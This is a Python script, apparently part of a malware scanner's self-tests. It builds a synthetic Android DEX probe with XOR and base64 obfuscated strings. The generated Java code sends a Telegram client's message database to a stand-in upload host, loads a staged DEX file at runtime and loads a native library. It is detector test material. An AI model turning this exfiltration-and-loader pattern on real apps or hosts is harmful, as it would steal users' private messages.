"""Generates and builds the synthetic DEX self-test sample: hidden strings and loader patterns, no payload.

    py -3.13 tools/selftest/dex/make_probe.py <android.jar> <d8> <out.dex>
"""

import base64
import os
import subprocess
import sys
import tempfile
from pathlib import Path

KEY = [0x13, 0x37, 0x42]
BYTE_KEY = [0x5A, 0x21]


def xor_chars(s):
    return "".join(chr(ord(c) ^ KEY[i % len(KEY)]) for i, c in enumerate(s))


def xor_b64(s):
    return base64.b64encode(bytes(v ^ BYTE_KEY[i % 2] for i, v in enumerate(s.encode()))).decode()


def java(s):
    out = []
    for c in s:
        if 32 <= ord(c) < 127 and c not in "\"\\":
            out.append(c)
        else:
            # Octal escapes: javac expands \\uXXXX before lexing, so \\u0022 would close the literal.
            out.append("\\%03o" % ord(c))
    return '"' + "".join(out) + '"'


SOURCE = """package com.example.probe;

import android.util.Base64;
import java.io.File;
import java.net.HttpURLConnection;
import java.net.URL;

public class Probe {
    private static final byte[] KEY = {0x13, 0x37, 0x42};
    private static final String[] TABLE;

    static {
        TABLE = new String[]{x(@TABLE0@), x(@TABLE1@)};
    }

    static String x(String s) {
        char[] c = s.toCharArray();
        for (int i = 0; i < c.length; i++) {
            c[i] = (char) (c[i] ^ KEY[i % KEY.length]);
        }
        return new String(c);
    }

    static String d(String s) {
        byte[] b = Base64.decode(s, Base64.DEFAULT);
        for (int i = 0; i < b.length; i++) {
            b[i] = (byte) (b[i] ^ (i % 2 == 0 ? 0x5a : 0x21));
        }
        return new String(b);
    }

    static String t(int i) {
        return TABLE[i];
    }

    public static void run(Object ctx) throws Exception {
        URL url = new URL(x(@UPLOAD@));
        HttpURLConnection conn = (HttpURLConnection) url.openConnection();
        Class<?> storage = Class.forName(d(@STORAGE@));
        Object db = storage.getMethod("getDatabase").invoke(null);
        conn.getOutputStream().write(String.valueOf(db).getBytes());
        File dex = new File(d(@STAGE@));
        new dalvik.system.DexClassLoader(dex.getPath(), "/tmp", null, Probe.class.getClassLoader());
        System.loadLibrary(t(1));
        new URL(t(0)).openStream();
    }
}
"""

VALUES = {
    "@TABLE0@": java(xor_chars("http://selftest.invalid/table")),
    "@TABLE1@": java(xor_chars("selftest")),
    "@UPLOAD@": java(xor_chars("https://selftest.invalid/api/upload")),
    "@STORAGE@": java(xor_b64("org.telegram.messenger.MessagesStorage")),
    "@STAGE@": java(xor_b64("/data/user/0/com.exteragram.messenger/files/stage.dex")),
}


def main():
    android_jar, d8, out = sys.argv[1:4]
    source = SOURCE
    for key, value in VALUES.items():
        source = source.replace(key, value)
    with tempfile.TemporaryDirectory() as tmp:
        src = Path(tmp) / "com" / "example" / "probe" / "Probe.java"
        src.parent.mkdir(parents=True)
        src.write_text(source, encoding="utf-8")
        classes = Path(tmp) / "classes"
        classes.mkdir()
        subprocess.run(["javac", "--release", "8", "-cp", android_jar, "-d", str(classes), str(src)], check=True)
        subprocess.run([d8, "--min-api", "26", "--lib", android_jar, "--output", tmp,
                        *[str(p) for p in classes.rglob("*.class")]], check=True, shell=os.name == "nt")
        Path(out).write_bytes((Path(tmp) / "classes.dex").read_bytes())
    print("wrote", out)


if __name__ == "__main__":
    main()
